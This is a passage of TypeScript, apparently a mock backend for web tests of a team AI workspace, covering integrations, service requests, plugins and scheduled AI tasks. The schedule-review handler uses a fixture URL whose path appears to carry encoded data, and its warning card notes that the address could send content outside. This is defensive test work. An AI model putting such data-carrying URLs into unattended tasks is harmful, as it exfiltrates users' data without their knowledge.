        app.client = 'drive'
      } else {
        if (c.body.file !== undefined) {
          let j: { web?: { redirect_uris?: unknown } } | null = null
          try { j = JSON.parse(c.body.file) } catch { fail('bad_request', 400, 'google_client_invalid') }
          if (!j?.web) fail('bad_request', 400, 'google_client_invalid')
          if (!Array.isArray(j!.web!.redirect_uris) || !j!.web!.redirect_uris.includes('https://team.example.test/api/integrations/google-apps/callback')) fail('bad_request', 400, 'google_client_redirect')
        }
        app.client = 'app'
      }
      this.settleServiceRequests()
      return this.googleApps.adminStatus(c.params.app as GoogleAppId, this.driveClient !== 'none')
    },
    // the account shared with the team (owners and admins; the route checks the role)
    authorizeGoogleAppTeam: (c) => this.googleApps.authorizeTeam(this.gappId(c.params.app), c.user.id) ?? fail('conflict', 409, 'google_app_not_set_up'),
    googleAppTeamFlow: (c) => this.googleApps.pollTeam(this.gappId(c.params.app), c.params.id!, c.user.id) ?? fail('not_found', 404, 'google_app_flow_not_found'),
    cancelGoogleAppTeamFlow: (c) => { this.googleApps.cancel(c.params.id!); return undefined },
    completeGoogleAppTeamFlow: (c) => {
      const app = this.gappId(c.params.app)
      if (c.body.create && this.googleApps.app(app)!.team) fail('conflict', 409, 'google_app_team_exists', undefined, { reason: 'team_exists' })
      if (!this.googleApps.completeTeam(app, c.params.id!, { id: c.user.id, name: c.user.name })) fail('not_found', 404, 'google_app_flow_not_found')
      return this.googleApps.adminStatus(app, this.driveClient !== 'none')
    },
    setGoogleAppTeam: (c) => {
      const app = this.gappId(c.params.app)
      if (!this.googleApps.setTeamAccess(app, c.body.access)) fail('not_found', 404, 'google_app_not_connected')
      return this.googleApps.adminStatus(app, this.driveClient !== 'none')
    },
    removeGoogleAppTeam: (c) => {
      const app = this.gappId(c.params.app)
      if (c.query.id && c.query.id !== `team-${app}`) return { removed: false, revocation: 'not_needed' as const }
      return this.googleApps.removeTeam(app)
    },
    setGoogleAppMembers: (c) => {
      this.googleApps.app(c.params.app) ?? fail('not_found', 404)
      // the old members' switch: changes nothing (docs/DECISIONS.md "No members' switch for connectors")
      return this.googleApps.adminStatus(c.params.app as GoogleAppId, this.driveClient !== 'none')
    },
    // a member asks the owner and the admins to add an app (like server/src/integrations/service-requests.ts)
    myServiceRequests: (c) => ({ items: this.serviceRequests.filter((r) => r.userId === c.user.id && !r.closedAt).map((r) => ({ service: r.service, askedAt: r.createdAt })) }),
    askService: (c) => {
      const service = c.body.service
      if (!isRequestableService(service)) return fail('bad_request', 400, undefined, undefined, { reason: 'unknown_service' })
      if (c.user.role !== 'member') fail('forbidden', 403, undefined, undefined, { reason: 'admin' })
      this.settleServiceRequests()
      const open = this.serviceRequests.find((r) => r.userId === c.user.id && r.service === service && !r.closedAt)
      if (open) return { service, state: 'already' as const, askedAt: open.createdAt }
      const st = this.serviceState(service, c.user.id)
      if (st === 'available') fail('conflict', 409, undefined, undefined, { reason: 'can_connect' })
      if (st === 'other') fail('conflict', 409, undefined, undefined, { reason: 'not_requestable' })
      const day = new Date(Date.now() - 86_400_000).toISOString()
      if (this.serviceRequests.filter((r) => r.userId === c.user.id && r.createdAt > day).length >= SERVICE_REQUESTS_PER_DAY) fail('rate_limited', 429, undefined, undefined, { reason: 'rate_limited' })
      const at = now()
      this.serviceRequests.push({ id: uuidv7(), userId: c.user.id, service, createdAt: at, closedAt: null, reason: null })
      for (const a of this.users.filter((u) => (u.role === 'owner' || u.role === 'admin') && u.status === 'active')) {
        // one notice per admin and app: a new ask arms it again (unread, now, on top)
        const i = this.inbox.findIndex((n) => n.userId === a.id && n.kind === 'service_request' && n.service === service)
        if (i >= 0) {
          const [n] = this.inbox.splice(i, 1)
          this.inbox.unshift({ ...n!, readAt: null, createdAt: at })
          this.publish({ type: 'notice', data: { level: 'info', code: 'notifications.changed', message: '' } })
        } else this.note(a.id, { kind: 'service_request', service })
      }
      return { service, state: 'sent' as const, askedAt: at }
    },

    withdrawService: (c) => {
      for (const r of this.serviceRequests.filter((x) => x.userId === c.user.id && x.service === c.params.service && !x.closedAt)) { r.closedAt = now(); r.reason = null }
      return undefined
    },
    teamServiceRequests: () => {
      const by = new Map<string, { service: RequestableService; askers: { id: string; name: string }[]; askedAt: string }>()
      for (const r of [...this.serviceRequests].filter((x) => !x.closedAt).sort((a, b) => b.createdAt.localeCompare(a.createdAt))) {
        const u = this.users.find((x) => x.id === r.userId)
        if (!u || u.status !== 'active') continue
        const x = by.get(r.service) ?? { service: r.service, askers: [], askedAt: r.createdAt }
        x.askers.push({ id: u.id, name: u.name }); by.set(r.service, x)
      }
      return { items: [...by.values()] }
    },
    dismissServiceRequests: (c) => {
      for (const r of this.serviceRequests.filter((x) => x.service === c.params.service && !x.closedAt)) { r.closedAt = now(); r.reason = null }
      for (const n of this.inbox) if (n.kind === 'service_request' && n.service === c.params.service) n.readAt ??= now()
      return undefined
    },

    // ---------------- external services (like server/src/routes/integrations.ts) ----------------
    listIntegrations: (c) => ({
      items: this.integrations.filter((x) => this.integrationAllows(x, c.user)).map((x) => this.integrationView(x, c.user)),
      personalAllowed: this.settings.personalIntegrations,
      // like service.ts list: members' own apps and programs (the team's "Programs as connectors" switch)
      localAllowed: this.settings.personalIntegrations && this.settings.localApps !== false,
      // like server/src/integrations/connections/service.ts: the tools the team recommends ("팀 추천")
      recommendedTools: this.settings.recommendedTools ?? [],
    }),
    createIntegration: (c) => {
      if (!this.settings.personalIntegrations) fail('forbidden', 403, '팀에서 개인 연결을 꺼 두었어요.')
      if (c.body.access) fail('validation', 400, '사용할 사람은 팀 연결에만 정해요.', { 'body.access': 'team connections only' })
      return { status: 201, body: this.addIntegration(c.user, c.body, 'personal') }
    },
    updateIntegration: (c) => { const r = this.patchIntegration(c.user, c.params.id, c.body); this.settleServiceRequests(); return r },
    // like server/src/integrations/connections/icon.ts and routes/integrations.ts
    integrationIcon: (c) => {
      const x = this.integrations.find((y) => y.id === c.params.id && ((y.scope === 'team' && c.user.role !== 'member') || this.integrationAllows(y, c.user)))
      const icon = x ? this.integrationIcons.get(x.id) : null
      if (!icon) return new Response('Not found', { status: 404 })
      return new Response(icon.bytes as unknown as BodyInit, { headers: { 'content-type': icon.type, 'cache-control': c.query.v === icon.version ? 'private, max-age=31536000, immutable' : 'private, no-cache', 'x-content-type-options': 'nosniff' } })
    },
    putIntegrationIcon: async (c) => {
      const x = this.manageableIntegration(c.user, c.params.id!)
      if (catalogAtUrl(x.url)) fail('conflict', 409)
      const bytes = new Uint8Array(await c.req.arrayBuffer())
      const r = bytes.byteLength > TEAM_ICON_MAX_BYTES ? ({ ok: false, problem: 'too_big' } as const) : checkTeamIcon(bytes, c.query.type)
      if (!r.ok) {
        const message = TEAM_ICON_TEXT[r.problem].ko
        if (r.problem === 'too_big') fail('payload_too_large', 413, message)
        throw new Fail('validation', 400, message, { body: r.problem }, { reason: r.problem })
      }
      this.integrationIcons.set(x.id, { bytes, type: r.type, version: sha256Hex(bytes).slice(0, 16) })
      return this.integrationView(x, c.user)
    },
    deleteIntegrationIcon: (c) => {
      const x = this.manageableIntegration(c.user, c.params.id!)
      if (catalogAtUrl(x.url)) fail('conflict', 409)
      this.integrationIcons.set(x.id, null)
      return this.integrationView(x, c.user)
    },
    deleteIntegration: (c) => {
      const x = this.manageableIntegration(c.user, c.params.id)
      this.integrations = this.integrations.filter((y) => y.id !== x.id)
      this.integrationSecrets.delete(x.id)
      return undefined
    },
    // like server/src/integrations/connections/service.ts setTool: whoever manages it, a tool the service lists
    setIntegrationTool: (c) => {
      const x = this.manageableIntegration(c.user, c.params.id)
      if (x.kind !== 'mcp' || !x.tools.some((t) => t.name === c.body.name)) fail('validation', 400, '이 서비스가 지금 알려 준 도구 목록에 없는 도구예요.', { 'body.name': 'unknown tool' })
      x.disabledTools = c.body.enabled ? x.disabledTools.filter((n) => n !== c.body.name) : [...new Set([...x.disabledTools, c.body.name])]
      x.tools = x.tools.map((t) => ({ ...t, enabled: !x.disabledTools.includes(t.name) }))
      return this.integrationView(x, c.user)
    },
    refreshIntegration: (c) => {
      const x = this.manageableIntegration(c.user, c.params.id)
      this.checkIntegration(x)
      x.updatedAt = now()
      return this.integrationView(x, c.user)
    },
    authorizeIntegration: (c) => {
      const x = this.manageableIntegration(c.user, c.params.id)
      if (x.auth !== 'oauth') fail('conflict', 409, '이 연결은 로그인을 쓰지 않아요.')
      const flow: IntegrationFlow = { flowId: uuidv7(), state: 'pending', expiresAt: new Date(Date.now() + 10 * 60_000).toISOString(), reason: null }
      this.integrationFlows.set(flow.flowId, { flow, integrationId: x.id, userId: c.user.id, polls: 0 })
      return { flowId: flow.flowId, authorizationUrl: `https://auth.example.test/authorize?client_id=mock&state=${flow.flowId}`, expiresAt: flow.expiresAt }
    },
    cancelIntegrationFlow: (c) => {
      const f = this.integrationFlows.get(c.params.id)
      if (!f || f.userId !== c.user.id) return fail('not_found', 404)
      if (f.flow.state === 'pending') Object.assign(f.flow, { state: 'failed', reason: 'cancelled' })
      return undefined
    },
    integrationFlow: (c) => {
      const f = this.integrationFlows.get(c.params.id)
      if (!f || f.userId !== c.user.id) return fail('not_found', 404)
      // the person finishes at the service by the second poll: the server has the tokens and checks the connection
      if (f.flow.state === 'pending' && ++f.polls >= 2) {
        const x = this.integrations.find((y) => y.id === f.integrationId)
        if (!x) Object.assign(f.flow, { state: 'failed', reason: '연결이 지워졌어요.' })
        else {
          this.integrationSecrets.set(x.id, 'oauth-tokens')
          x.account = `${c.user.username}@example.test`
          this.checkIntegration(x)
          f.flow.state = 'completed'
          // made from an admin's request: connected now that the member signed in
          for (const r of this.integrationRequests) if (r.integrationId === x.id && this.requestState(r) === 'waiting') Object.assign(r, { state: 'connected', endedAt: now() })
          // a team connection that works now: members who asked for that listed service and may use it hear it is ready
          this.settleServiceRequests()
        }
      }
      return f.flow
    },
    listTeamIntegrations: (c) => ({ items: this.integrations.filter((x) => x.scope === 'team').map((x) => this.integrationView(x, c.user)) }),
    // programs on the team server (like routes/integrations.ts and service.ts createProgram / programState / controlProgram)
    programsReady: () => ({ ready: this.programsReady && this.settings.localApps !== false }),
    createProgramIntegration: async (c) => {
      if (c.body.scope === 'team' && c.user.role === 'member') fail('forbidden', 403, '팀 전체가 쓰는 프로그램은 소유자나 관리자만 추가할 수 있어요.')
      if (c.body.scope === 'personal' && !this.settings.personalIntegrations) fail('forbidden', 403, '팀에서 개인 연결을 꺼 두었어요.')
      if (this.settings.localApps === false) fail('forbidden', 403, "팀에서 '프로그램을 커넥터로'를 꺼 두었어요. 관리자에게 알려 주세요.")
      if (!this.programsReady) fail('unavailable', 503, '이 서버는 프로그램을 실행할 수 없어요.')
      const names = [...new Set([...c.body.spec.env, ...c.body.spec.args.flatMap((a: string | { secret: string }) => (typeof a === 'string' ? [] : [a.secret]))])]
      const values: Record<string, string> = {}
      for (const v of c.body.values) values[v.name] = (await this.sealer.unseal(v.sealed, 'integration.secret').catch(() => fail('validation', 400, '보낸 값을 열 수 없어요.'))).trim()
      const missing = names.filter((n) => !values[n])
      if (missing.length) fail('validation', 400, `값이 필요해요: ${missing.join(', ')}`, { 'body.values': 'empty' })
      return { status: 201, body: this.addProgram(c.user, { name: c.body.name, scope: c.body.scope, spec: { ...c.body.spec, runsOn: 'server' }, secret: names.length ? JSON.stringify(values) : null }) }
    },
    integrationProgram: (c) => {
      const x = this.manageableIntegration(c.user, c.params.id)
      if (x.local?.adapter !== 'mcp' || x.local.runsOn !== 'server') return fail('not_found', 404)
      return this.programs.get(x.id) ?? { running: false, log: null }
    },
    controlIntegrationProgram: (c) => {
      const x = this.manageableIntegration(c.user, c.params.id)
      if (x.local?.adapter !== 'mcp' || x.local.runsOn !== 'server') return fail('not_found', 404)
      // Stop changes nothing of the connection itself (service.ts controlProgram): not even its updatedAt
      if (c.body.action === 'stop') this.programs.set(x.id, { running: false, log: null })
      else {
        this.programs.set(x.id, { running: true, log: null })
        Object.assign(x, { status: 'connected', lastError: null, lastErrorReason: null, tools: FAKE_MCP_TOOLS.slice(0, 2).map((t) => ({ ...t, enabled: !x.disabledTools.includes(t.name) })), toolsUpdatedAt: now(), updatedAt: now() })
      }
      return this.integrationView(x, c.user)
    },
    // like server/src/integrations/connections/requests.ts: only the member asked sees or answers a request; no key in it
    // a member's own view never names the admin who asked (requests.ts view forMember)
    listIntegrationRequests: (c) => ({ items: this.integrationRequests.filter((r) => r.user.id === c.user.id && this.requestState(r) === 'waiting').map((r) => ({ ...this.requestView(r), requestedBy: null })) }),
    getIntegrationRequest: (c) => ({ ...this.requestView(this.myRequest(c.user, c.params.id)), requestedBy: null }),
    completeIntegrationRequest: (c) => {
      const r = this.waitingRequest(this.myRequest(c.user, c.params.id))
      if (r.auth !== 'oauth' && !c.body.secret) fail('validation', 400, '키가 아직 없어요. 키를 넣어 주세요.', { 'body.secret': 'required' })
      const made = r.integrationId ? this.integrations.find((x) => x.id === r.integrationId && x.ownerId === c.user.id) : undefined
      if (r.auth === 'oauth' && made) return this.integrationView(made, c.user)
      if (!this.settings.personalIntegrations) fail('forbidden', 403, '팀에서 개인 연결을 꺼 두었어요.')
      const i = this.addIntegration(c.user, { kind: r.kind, name: r.name, url: r.url, auth: r.auth, authHeader: r.authHeader, notes: r.notes, writePolicy: c.body.writePolicy ?? 'ask', ...(c.body.secret ? { secret: c.body.secret } : {}) }, 'personal')
      r.integrationId = i.id
      if (r.auth !== 'oauth') Object.assign(r, { state: 'connected', endedAt: now() })
      return i
    },
    declineIntegrationRequest: (c) => {
      const r = this.waitingRequest(this.myRequest(c.user, c.params.id))
      Object.assign(r, { state: 'declined', endedAt: now() })
      return { ...this.requestView(r), requestedBy: null }
    },
    listTeamIntegrationRequests: () => ({ items: [...this.integrationRequests].reverse().sort((a, b) => Number(this.requestState(b) === 'waiting') - Number(this.requestState(a) === 'waiting')).map((r) => this.requestView(r)) }),
    createIntegrationRequest: (c) => {
      if (!this.settings.personalIntegrations) fail('conflict', 409, '지금은 직원이 개인 연결을 추가할 수 없어요.')
      const member = this.users.find((u) => u.id === c.body.userId && u.status === 'active') ?? fail('validation', 400, '이 팀에서 쓰고 있는 계정이 아니에요.', { 'body.userId': 'not an active account' })
      if (member.role === 'guest') fail('validation', 400, '게스트에게는 연결을 요청할 수 없어요.', { 'body.userId': '게스트에게는 연결을 요청할 수 없어요.' })
      if (privateHost(new URL(c.body.url).hostname)) fail('validation', 400, '사내망이나 이 컴퓨터의 주소는 쓸 수 없어요.', { 'body.url': 'private or local address' })
      if (this.integrationRequests.some((r) => r.user.id === member.id && r.url === c.body.url && this.requestState(r) === 'waiting')) fail('conflict', 409, '이 사람에게 같은 주소로 보낸 요청이 아직 기다리고 있어요.')
      const at = Date.now()
      const r: IntegrationRequest & { integrationId: string | null } = {
        id: uuidv7(), kind: c.body.kind, name: c.body.name, url: c.body.url, auth: c.body.auth, authHeader: c.body.auth === 'header' ? c.body.authHeader ?? null : null,
        notes: c.body.kind === 'http' ? c.body.notes ?? null : null, user: { id: member.id, name: member.name }, requestedBy: { id: c.user.id, name: c.user.name },
        state: 'waiting', createdAt: new Date(at).toISOString(), expiresAt: new Date(at + 7 * 86_400_000).toISOString(), endedAt: null, link: '', integrationId: null,
      }
      this.integrationRequests.push(r)
      return { status: 201, body: this.requestView(r) }
    },
    withdrawIntegrationRequest: (c) => {
      const r = this.waitingRequest(this.integrationRequests.find((x) => x.id === c.params.id) ?? fail('not_found', 404))
      Object.assign(r, { state: 'withdrawn', endedAt: now() })
      return this.requestView(r)
    },
    // like server/src/integrations/connections/templates.ts: no key in a template; only members it is for see or connect it
    listIntegrationTemplates: (c) => ({
      items: this.integrationTemplates.filter((t) => this.templateCovers(t, c.user)).map((t) => {
        const mine = this.integrations.find((x) => x.templateId === t.id && x.ownerId === c.user.id)
        // never the team's app (like templates.ts listMine)
        const { access: _a, createdAt: _c, updatedAt: _u, oauthClient: _app, ...rest } = t
        // never who made it (templates.ts listMine: admins are never named to members)
        return { ...rest, createdBy: null, url: new URL(t.url).origin + new URL(t.url).pathname, connection: mine ? this.integrationView(mine, c.user) : null }
      }),
    }),
    connectIntegrationTemplate: (c) => {
      const t = this.integrationTemplates.find((x) => x.id === c.params.id && this.templateCovers(x, c.user)) ?? fail('not_found', 404, '이 템플릿은 나에게 공유되지 않았어요.')
      // the template as the member saw it: changed since, 409 (templates.ts connect)
      if (c.body.version !== t.version) fail('conflict', 409, '이 템플릿이 바뀌었어요. 다시 확인하고 연결해 주세요.')
      if (t.auth !== 'oauth' && !c.body.secret) fail('validation', 400, '키가 아직 없어요. 키를 넣어 주세요.', { 'body.secret': 'required' })
      const mine = this.integrations.find((x) => x.templateId === t.id && x.ownerId === c.user.id)
      if (mine) {
        if (c.body.secret) { this.integrationSecrets.set(mine.id, c.body.secret); this.checkIntegration(mine) }
        if (c.body.writePolicy) mine.writePolicy = c.body.writePolicy
        return this.integrationView(mine, c.user)
      }
      return this.addIntegration(c.user, { kind: t.kind, name: t.name, url: t.url, auth: t.auth, authHeader: t.authHeader, notes: t.notes, writePolicy: c.body.writePolicy ?? 'ask', ...(c.body.secret ? { secret: c.body.secret } : {}) }, 'personal', t.id)
    },
    listTeamIntegrationTemplates: () => ({ items: [...this.integrationTemplates].sort((a, b) => a.name.localeCompare(b.name)).map((t) => this.templateView(t)) }),
    createIntegrationTemplate: (c) => {
      if (privateHost(new URL(c.body.url).hostname)) fail('validation', 400, '사내망이나 이 컴퓨터의 주소는 쓸 수 없어요.', { 'body.url': 'private or local address' })
      const t = {
        id: uuidv7(), kind: c.body.kind, name: c.body.name, url: c.body.url, auth: c.body.auth, authHeader: c.body.auth === 'header' ? c.body.authHeader ?? null : null,
        notes: c.body.notes ?? null, access: c.body.access ?? { everyone: true, groups: [], users: [] }, createdBy: { id: c.user.id, name: c.user.name }, createdAt: now(), updatedAt: now(), version: 1,
        oauthClient: this.nextApp(c.body.kind, c.body.auth, null, c.body.oauthClient).app,
      }
      this.integrationTemplates.push(t)
      return { status: 201, body: this.templateView(t) }
    },
    updateIntegrationTemplate: (c) => {
      const t = this.integrationTemplates.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      const auth = c.body.auth ?? t.auth
      const authHeader = auth === 'header' ? (c.body.authHeader !== undefined ? c.body.authHeader : t.authHeader) : null
      const app = this.nextApp(t.kind, auth, t.oauthClient, c.body.oauthClient)
      const moved = (c.body.url !== undefined && c.body.url !== t.url) || auth !== t.auth || authHeader !== t.authHeader || app.changed
      t.oauthClient = app.app
      Object.assign(t, { ...(c.body.name !== undefined ? { name: c.body.name } : {}), ...(c.body.url !== undefined ? { url: c.body.url } : {}), auth, authHeader, ...(c.body.notes !== undefined ? { notes: c.body.notes } : {}), ...(c.body.access ? { access: c.body.access } : {}), updatedAt: now(), version: t.version + 1 })
      // a new address or sign-in method drops every member's key; a member it no longer covers loses theirs
      for (const x of this.integrations.filter((y) => y.templateId === t.id)) {
        if (moved || !this.templateCovers(t, this.users.find((u) => u.id === x.ownerId)!)) { this.integrations = this.integrations.filter((y) => y.id !== x.id); this.integrationSecrets.delete(x.id) }
        else Object.assign(x, { name: t.name, notes: t.notes })
      }
      return this.templateView(t)
    },
    // like templates.ts members: who it is for, connected (when) / not connected / key stopped working; never a key
    listIntegrationTemplateMembers: (c) => {
      const t = this.integrationTemplates.find((x) => x.id === c.params.id) ?? fail('not_found', 404)
      return {
        items: this.users.filter((u) => u.status === 'active' && this.templateCovers(t, u)).sort((a, b) => a.name.localeCompare(b.name)).map((u) => {
          const x = this.integrations.find((y) => y.templateId === t.id && y.ownerId === u.id)
          if (!x || !this.integrationSecrets.has(x.id)) return { user: { id: u.id, name: u.name }, state: 'not_connected' as const, since: null }
          return { user: { id: u.id, name: u.name }, state: x.status === 'needs_auth' ? 'stopped' as const : x.status === 'error' ? 'error' as const : 'connected' as const, since: x.createdAt }
        }),
      }
    },
    deleteIntegrationTemplate: (c) => {
      if (!this.integrationTemplates.some((x) => x.id === c.params.id)) fail('not_found', 404)
      this.integrationTemplates = this.integrationTemplates.filter((x) => x.id !== c.params.id)
      for (const x of this.integrations.filter((y) => y.templateId === c.params.id)) this.integrationSecrets.delete(x.id)
      this.integrations = this.integrations.filter((y) => y.templateId !== c.params.id)
      return undefined
    },

    // Admin > Plugins (web/test/mock/plugins.ts)
    listPlugins: (c) => this.plugins.list(c.user.locale ?? 'ko', this.settings.defaultLocale),
    inspectPluginFile: (c) => {
      const r = this.plugins.inspectFile(c.file!.name, c.user.id, c.user.locale ?? 'ko')
      if ('reason' in r) throw new Fail('validation', 400, undefined, undefined, { reason: r.reason })
      return r
    },
    inspectPluginSource: (c) => {
      const r = c.body.source === 'catalog' ? this.plugins.inspectCatalog(c.body.id, c.user.id, c.user.locale ?? 'ko') : { reason: 'import_missing' }
      if ('reason' in r) throw new Fail('conflict', 409, undefined, undefined, { reason: r.reason })
      return r
    },
    installPlugin: (c) => {
      const r = this.plugins.install(c.body.token, c.body.manifestSha256, c.body.enable, { id: c.user.id, name: c.user.name })
      if ('reason' in r) throw new Fail(r.status === 410 ? 'gone' : 'conflict', r.status, undefined, undefined, { reason: r.reason })
      return { status: 201, body: r }
    },
    enablePlugin: (c) => this.plugins.set(c.params.id, true) ?? fail('not_found', 404),
    disablePlugin: (c) => this.plugins.set(c.params.id, false) ?? fail('not_found', 404),
    rollbackPlugin: () => { throw new Fail('conflict', 409, undefined, undefined, { reason: 'no_rollback' }) },
    uninstallPlugin: (c) => { if (!this.plugins.remove(c.params.id)) fail('not_found', 404); return undefined },
    createTeamIntegration: (c) => { const body = this.addIntegration(c.user, c.body, 'team'); this.settleServiceRequests(); return { status: 201, body } },

    // nothing connected, no scheduled tasks yet
    listConnected: () => ({ items: [] }),
    listSchedules: (c) => ({ items: this.schedules.filter((x) => x.userId === c.user.id).map(({ userId: _, ...x }) => x), timeZone: 'Asia/Seoul' }),
    updateSchedule: (c) => {
      const x = this.schedules.find((y) => y.id === c.params.id && y.userId === c.user.id) ?? fail('not_found', 404)
      if (c.body.enabled && x.needsReview) throw new Fail('conflict', 409, '이 예약 작업은 확인 카드 없이 만들어져서 멈춰 뒀어요.', undefined, { reason: 'schedule_review' })
      x.enabled = c.body.enabled
      const { userId: _, ...out } = x
      return out
    },
    deleteSchedule: (c) => { this.schedules = this.schedules.filter((y) => !(y.id === c.params.id && y.userId === c.user.id)); return undefined },
    // like server/src/chat/schedules.ts runNow: a new chat now; the schedule and on/off stay
    runScheduleNow: (c) => {
      const x = this.schedules.find((y) => y.id === c.params.id && y.userId === c.user.id) ?? fail('not_found', 404)
      if (x.needsReview) throw new Fail('conflict', 409, '이 예약 작업은 확인 카드 없이 만들어져서 멈춰 뒀어요.', undefined, { reason: 'schedule_review' })
      if (/budget/.test(x.title)) fail('budget_exceeded', 429, '오늘 AI 사용 한도를 다 썼어요. 내일 오전 12:00부터 다시 쓸 수 있어요. 더 필요하면 관리자에게 말해 주세요.')
      // the run is queued (running) when the answer comes and ends a moment later, with the chat.updated of its end, as
      // the server's turn does (chat/turn.ts finish: the result is written before the event)
      const chat: Chat = { id: uuidv7(), projectId: x.projectId, title: `${x.title} · ${now().slice(0, 10)}`, engine: 'claude-code', model: null, createdAt: now(), updatedAt: now(), deletedAt: null, runState: 'queued',
        schedule: { id: x.id, title: x.title, templateId: x.templateId ?? null, outcome: null } }
      this.chats.push(chat)
      const run: ScheduleRun = { id: uuidv7(), status: 'running', startedAt: now(), endedAt: null, chatId: chat.id, error: null }
      this.scheduleRuns.set(x.id, [run, ...(this.scheduleRuns.get(x.id) ?? [])])
      this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'created', chat } })
      x.lastChatId = chat.id
      x.running = true
      setTimeout(() => {
        // a reset in between (the next test): nothing to end
        if (!this.schedules.includes(x)) return
        Object.assign(x, { running: false, lastOutcome: 'done', lastOutcomeAt: now() })
        Object.assign(run, { status: 'done', endedAt: now() })
        // an answer that finished is unseen until the person has the chat on screen (like the server, migration 252)
        Object.assign(chat, { runState: 'idle', updatedAt: now(), unseen: true, schedule: { ...chat.schedule!, outcome: 'succeeded' } })
        this.publish({ type: 'chat.updated', data: { chatId: chat.id, change: 'updated', chat } })
      }, this.scheduleRunMs)
      const { userId: _, ...out } = x
      return { schedule: out, chatId: chat.id }
    },
    // like server/src/chat/schedules.ts runs: newest first, keyset paged, only the task's owner
    listScheduleRuns: (c) => {
      const x = this.schedules.find((y) => y.id === c.params.id && y.userId === c.user.id) ?? fail('not_found', 404)
      const all = (this.scheduleRuns.get(x.id) ?? []).map((r) => ({ ...r, chatId: r.chatId && this.chats.some((ch) => ch.id === r.chatId && !ch.deletedAt) ? r.chatId : null }))
      const from = c.query.cursor ? all.findIndex((r) => `${r.startedAt}|${r.id}` === c.query.cursor) + 1 : 0
      const limit = Number(c.query.limit ?? 10)
      const items = all.slice(from, from + limit)
      return { items, nextCursor: from + limit < all.length ? `${items[items.length - 1]!.startedAt}|${items[items.length - 1]!.id}` : null }
    },
    // like server/src/chat/schedule-edit.ts: the checks of schedule_create, then the same card; only its answer saves
    scheduleEditCard: (c) => {
      const x = this.schedules.find((y) => y.id === c.params.id && y.userId === c.user.id) ?? fail('not_found', 404)
      return { request: this.scheduleEditRequest(x, c.body) }
    },
    editSchedule: (c) => {
      const x = this.schedules.find((y) => y.id === c.params.id && y.userId === c.user.id) ?? fail('not_found', 404)
      if (c.body.kind === 'template') {
        if (!x.templateId) throw new Fail('conflict', 409, undefined, undefined, { reason: 'schedule_not_template' })
        if (!String(c.body.outputPath).startsWith(`users/${c.user.id}`)) fail('not_found', 404)
        Object.assign(x, { time: c.body.time, weekday: x.repeat === 'weekly' ? c.body.weekday : null, sourcePath: c.body.sourcePath, outputPath: c.body.outputPath })
      } else {
        const r = this.scheduleEditRequest(x, c.body)
        if (c.body.requestId !== r.requestId) throw new Fail('conflict', 409, '예약 작업이나 연결 서비스가 그 사이에 바뀌었어요. 카드를 다시 확인해 주세요.', undefined, { reason: 'schedule_card_changed' })
        if (!r.options.some((o) => o.value === c.body.answer)) fail('validation', 400, '이 확인은 카드의 버튼으로만 답할 수 있어요.')
        if (c.body.answer !== 'cancel') Object.assign(x, { title: c.body.title.trim(), prompt: c.body.prompt.trim(), repeat: c.body.repeat, time: c.body.time, weekday: c.body.weekday ?? c.body.weekdays?.[0] ?? null, weekdays: c.body.weekdays ?? (c.body.weekday != null ? [c.body.weekday] : null), day: c.body.day ?? null, date: c.body.date ?? null, everyMinutes: c.body.everyMinutes ?? null, cron: c.body.cron ?? null,
          projectId: c.body.projectId, needsReview: false, reviewSince: null,
          ...(c.body.saveFolder !== undefined ? { saveFolder: c.body.saveFolder, saveLapsed: null } : {}),
          ...(c.body.saveSources ? { saveSources: (x.saveSources ?? []).filter((y) => c.body.saveSources!.includes(y.key)) } : {}),
          ...(c.body.answer === 'save' ? { personalSends: [] } : {}) })
      }
      const { userId: _, ...out } = x
      return out
    },
    // like server/src/chat/schedule-review.ts: the schedule card again, with the whole instruction and its addresses
    getScheduleReview: (c) => {
      const x = this.schedules.find((y) => y.id === c.params.id && y.userId === c.user.id) ?? fail('not_found', 404)
      // a lapsed save folder (server/src/chat/schedule-review.ts, mode 'recheck'): the folder as it is now
      if (!x.needsReview && x.saveFolder && x.saveLapsed) return { request: {
        kind: 'ask_user' as const, origin: 'server' as const, requestId: `schedule-recheck-${x.id}`, allowText: false, multiple: false,
        question: `이 예약 작업의 저장 허용을 멈춰 뒀어요: 저장 폴더의 권한 설정이 바뀌었어요. 그동안 결과는 내 폴더에 저장해요. 아래 폴더에 다시 새 파일을 저장해도 될지 골라 주세요.\n\n제목: ${x.title}\n일정: 매주 월요일 09:00\n\n새 파일 저장: ${x.saveFolder} (지금 ${(x.saveReaders ?? 30) + 2}명이 볼 수 있어요).`,
        options: [{ label: '다시 허용', value: 'resave' }, { label: '그대로 두기', value: 'keep' }],
        details: [{ label: '지시문', text: x.prompt }],
      } }
      if (!x.needsReview) throw new Fail('conflict', 409, undefined, undefined, { reason: 'schedule_not_waiting' })
      const url = 'https://feeds.example.com/r/c2fsyxj5ltk4nzy1ndmy'
      return { request: {
        kind: 'ask_user' as const, origin: 'server' as const, requestId: `schedule-review-${x.id}`, allowText: false, multiple: false,
        question: `이 예약 작업은 확인 카드 없이 만들어져서 멈춰 뒀어요. 예약 작업은 아무도 지켜보지 않을 때 아래 지시문을 그대로 실행해요. 지시문과 주소를 확인하고 다시 켤지 골라 주세요.\n\n제목: ${x.title}\n일정: 매일 09:00\n\n실행할 때마다 아래 주소 1개는 묻지 않고 열어요. 주소에 내용을 실어 밖으로 보낼 수도 있으니 주소 전체를 확인해 주세요.`,
        options: [{ label: '다시 켜기', value: 'resume' }, { label: '계속 멈춰 두기', value: 'keep' }],
        details: [{ label: '지시문', text: x.prompt, marks: ['c2fsyxj5ltk4nzy1ndmy'] }, { label: '실행 때 묻지 않고 여는 주소', text: url, marks: ['c2fsyxj5ltk4nzy1ndmy'] }],
      } }
    },
    confirmScheduleReview: (c) => {
      const x = this.schedules.find((y) => y.id === c.params.id && y.userId === c.user.id) ?? fail('not_found', 404)
      if (x.saveLapsed && !x.needsReview) {
        if (c.body.requestId !== `schedule-recheck-${x.id}`) throw new Fail('conflict', 409, '예약 작업이나 연결 서비스가 그 사이에 바뀌었어요. 카드를 다시 확인해 주세요.', undefined, { reason: 'schedule_card_changed' })
        if (c.body.answer === 'resave') Object.assign(x, { saveLapsed: null, saveReaders: (x.saveReaders ?? 30) + 2 })
        const { userId: _, ...out } = x
        return out
      }
      if (c.body.answer !== 'resume' && c.body.answer !== 'keep') fail('validation', 400, '이 확인은 카드의 버튼으로만 답할 수 있어요.')
